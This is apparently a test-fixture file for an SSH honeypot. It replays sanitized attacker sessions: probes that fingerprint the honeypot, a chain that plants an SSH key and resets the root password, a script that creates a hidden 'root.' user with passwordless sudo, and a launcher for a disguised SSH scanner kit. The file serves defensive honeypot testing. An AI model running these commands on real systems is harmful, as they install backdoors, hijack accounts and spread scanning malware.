"""What real attackers sent to Room 22, made clean: other addresses, keys, passwords
and words. The shape is the original one. test_attacks.py plays it again after
every change, so that a trap that passed their exam once always passes it."""

KEY = 'ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEAroom22testkeyroom22testkeyroom22testkeyroom22testkey mdrfckr'

# --- 1. An exam of 29 questions. Each answer comes with its exit code. ------------------
QUESTIONS = ['cat /proc/loadavg', 'uptime', 'cat /proc/uptime', 'uname -a', 'uname -r', 'cat /proc/version', 'cat /proc/sys/kernel/osrelease', 'hostname', 'cat /proc/sys/kernel/hostname', 'uname -m', 'cat /etc/os-release',
             'cat /proc/cpuinfo', 'cat /proc/meminfo', 'cat /etc/debian_version', 'id -u root', 'date +%s', 'head -n 1 /proc/self/status', 'ls -l /etc/shadow', 'ls -l /bin/ls', 'wc -c < /proc/meminfo', 'stat -c %s /bin/ls',
             "grep -c '^processor' /proc/cpuinfo", "find /root /home /opt /srv /var/www /etc/worker -maxdepth 4 -type f -size -2M -exec grep -IlE 'cowrie|\\[REDACTED PRIVATE KEY\\]|token-[0-9a-f]{8,}|sk-[A-Za-z0-9_-]+[.][.][.]|AKIA[A-Z0-9]+[.][.][.]' {} + 2>/dev/null | head -n 8",
             'ls -ld /proc/1/exe 2>&1', 'cat /proc/sys/kernel/random/boot_id 2>&1', 'ls -ld /proc/self/exe 2>&1 || true', 'ls -ld /proc/thread-self/exe 2>&1 || true', 'cat /proc/1/comm 2>&1', 'test -d /run/systemd/system && echo yes || echo no']
EXAM = ''.join('echo __SSHB_%d__\n%s\nec=$?\necho\necho __SSHE_%d_${ec}__\n' % (i, q, i) for i, q in enumerate(QUESTIONS)) + 'exit 0'

# --- 2. The same idea, with a stopwatch on "top" and the processor time of every program --
EXAM2 = r'''echo "P1=$(cat /proc/1/comm 2>/dev/null)"
echo "P1X=$(readlink /proc/1/exe 2>/dev/null)"
echo "U=$(uname -r 2>/dev/null)"
echo "PV=$(awk '{print $3}' /proc/version 2>/dev/null)"
echo "H=$(hostname 2>/dev/null)"
echo "H2=$(cat /proc/sys/kernel/hostname 2>/dev/null)"
echo "UP=$(cut -d' ' -f1 /proc/uptime 2>/dev/null)"
echo "TASKS=$(ls -d /proc/[0-9]* 2>/dev/null | wc -l)"
echo "USR=$(wc -l < /etc/passwd 2>/dev/null)"
echo "REALUSR=$(awk -F: '$3>=1000 && $3<65534' /etc/passwd 2>/dev/null | wc -l)"
echo "HOMES=$(ls -d /home/* 2>/dev/null | wc -l)"
echo "DOCK=$([ -f /.dockerenv ] && echo 1 || echo 0)"
echo "CG=$(head -1 /proc/1/cgroup 2>/dev/null)"
echo "NET=$(ls /sys/class/net 2>/dev/null | wc -l)"
echo "TOP=$(top -bn1 2>&1 | head -1)"
S=$(date +%s); top -bn2 -d 3 >/dev/null 2>&1; echo "TOPD=$(( $(date +%s) - S ))"
echo "AUTHSZ=$(cat /var/log/auth.log /var/log/secure 2>/dev/null | wc -c)"
echo "AUTHSSH=$(cat /var/log/auth.log /var/log/secure 2>/dev/null | grep -c sshd)"
echo "HIST=$(cat ~/.bash_history /root/.bash_history 2>/dev/null | wc -c)"
echo "WHO=$(who 2>/dev/null | wc -l)"
echo "HPDIR=$(ls -d /opt/cowrie /var/log/cowrie /etc/cowrie /usr/share/cowrie /srv/honeypot /home/cowrie /opt/honeypot /var/lib/cowrie /root/cowrie 2>/dev/null | wc -l)"
awk '{c=$2; gsub(/[()]/,"",c); print "T:"c"="$14+$15}' /proc/[0-9]*/stat 2>/dev/null'''

# --- 3. Which tools are here, and where may I write? ------------------------------------
TOOLS = ('for n in wget curl nc netcat ncat socat ftpget tftp uclient-fetch fetch busybox toybox sh bash ash dash ksh echo printf cat chmod su sudo find grep sed awk crontab python python3 perl base64 docker ubus getcap; do p=$(command -v $n 2>/dev/null); [ -n "$p" ] && echo "T:$n=$p"; done; '
         'for p in /bin/wget /usr/bin/wget /usr/local/bin/wget /usr/bin/curl /bin/busybox /system/bin/toybox /bin/sh /bin/bash /usr/bin/echo /usr/bin/sudo /usr/bin/python3 /usr/bin/perl; do [ -x "$p" ] && echo "P:$p"; done; '
         'echo "BB:$(busybox --list 2>/dev/null | tr \'\\n\' \' \')"; echo "TB:$(toybox 2>/dev/null | tr \'\\n\' \' \')"; for d in /tmp /var/tmp /dev/shm .; do (cd "$d" 2>/dev/null && : > .scan_w 2>/dev/null && rm -f .scan_w 2>/dev/null && echo "W:$d"); done; echo "TEND"')

# --- 4. The gang that plants its key everywhere ------------------------------------------
CHAIN = ['cd ~; chattr -ia .ssh; lockr -ia .ssh', 'cd ~ && rm -rf .ssh && mkdir .ssh && echo "%s">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~' % KEY,
         'cat /proc/cpuinfo | grep name | wc -l', 'echo "root:%s"|chpasswd|bash', 'rm -rf /tmp/secure.sh; rm -rf /tmp/auth.sh; pkill -9 secure.sh; pkill -9 auth.sh; echo > /etc/hosts.deny; pkill -9 sleep;',
         "cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9;}'", "free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'", 'ls -lh $(which ls)', 'which ls', 'crontab -l', 'w', 'uname -m',
         'cat /proc/cpuinfo | grep model | grep name | wc -l', 'top', 'uname', 'uname -a', 'whoami', 'lscpu | grep Model', "df -h | head -n 2 | awk 'FNR == 2 {print $2;}'"]
CHAIN2 = "printf '%%s\\n' 'root:%s'|chpasswd|bash"

# --- 5. A second user that nobody sees, and its key --------------------------------------
HIDDEN_USER = r'''U='root.'
K='%s'
useradd --badname -m -s /bin/bash "$U" 2>/dev/null || useradd -m -s /bin/bash "$U" 2>/dev/null || true
LINE=$(getent passwd "$U" 2>/dev/null | head -n 1)
[ -n "$LINE" ] || LINE=$(awk -F: -v u="$U" '$1==u {print; exit}' /etc/passwd 2>/dev/null)
if command -v sudo >/dev/null 2>&1; then
  mkdir -p /etc/sudoers.d 2>/dev/null || true
  TMP=/etc/sudoers.d/.new.tmp
  SF=/etc/sudoers.d/rootdot
  printf '%%s ALL=(ALL) NOPASSWD:ALL\n' "$U" > "$TMP" 2>/dev/null || true
  chown 0:0 "$TMP" 2>/dev/null || true
  chmod 440 "$TMP" 2>/dev/null || true
  if command -v visudo >/dev/null 2>&1; then
    if visudo -cf "$TMP" >/dev/null 2>&1; then mv -f "$TMP" "$SF" 2>/dev/null || true; else rm -f "$TMP" 2>/dev/null || true; fi
  fi
fi
H=$(printf '%%s\n' "$LINE" | cut -d: -f6)
for P in "$H/.ssh" "$H/.ssh/authorized_keys"; do chattr -ia "$P" 2>/dev/null; lockr -ia "$P" 2>/dev/null; done
mkdir -p "$H/.ssh" && printf '%%s\n' "$K" >> "$H/.ssh/authorized_keys" && chmod 700 "$H/.ssh" && chmod 600 "$H/.ssh/authorized_keys"
grep -c mdrfckr "$H/.ssh/authorized_keys"
chattr +ia "$H/.ssh/authorized_keys"''' % KEY

# --- 6. A kit comes by SFTP, and this text starts it. tests/kit.py makes the kit. ---------
UNPACK = '''#!/bin/bash
cd /tmp
rm -rf .ssh
rm -rf .X291-unix
mkdir .X291-unix
cd .X291-unix
mv /tmp/dota3.tar.gz dota3.tar.gz
tar xf dota3.tar.gz
sleep 3s && cd /tmp/.X291-unix/.rsync/c
nohup /tmp/.X291-unix/.rsync/c/kthreadadd -t 150 -S 6 -s 6 -p 22 -P 0 -f 0 -k 1 -l 1 -i 0 /tmp/up.txt 192.168 >> /dev/null 2>1&
sleep 8m && nohup /tmp/.X291-unix/.rsync/c/kthreadadd -t 150 -S 6 -s 6 -p 22 -P 0 -f 0 -k 1 -l 1 -i 0 /tmp/up.txt 172.16 >> /dev/null 2>1&
sleep 20m && cd ..; /tmp/.X291-unix/.rsync/initall 2>1&
exit 0
'''

# --- 7. Lines that are broken, or that make no sense -------------------------------------
BROKEN = ['echo "root:x|chpasswd|bash', "echo 'root:x'|chpasswd|", '|chpasswd', 'chpasswd', 'chpasswd|bash', 'echo root|chpasswd|bash', 'echo -e "a\\nb\\nb"|passwd|bash', 'echo "root:a"|chpasswd|bash;', 'printf "root:"|chpasswd', 'echo ":x"|chpasswd|bash', '&& ls', 'ls &&', 'ls | | wc',
          'cat <<E', 'if true; then', 'for i in; do echo $i; done', 'done', '$(', '`', '${', '((', '[[ -f', 'echo $((1/0))', 'echo ${x:?no}', '>/dev/null', '< /nope cat', 'cd /tmp || cd /var/run || cd /mnt || cd /root || cd /; ./x; rm -rf x', '\x00\x01\x02', '\udcff\udcfe', 'a=(', 'x() {', 'eval "$(', '....', '/', '~', '"', "'",
          'echo c3Vkby1yYW5kb20= | base64 -d | bash | bash | bash', 'sh -c "sh -c \\"sh -c id\\""', 'awk', 'sed', 'xargs', 'while read l; do echo $l; done', '/bin/busybox', '/bin/busybox NOSUCH', 'tar', 'chattr', 'lockr', 'lockr +x', 'chattr +z /tmp', 'crontab', 'useradd', 'passwd nobody2', 'nohup', '(((((((((', '))))']
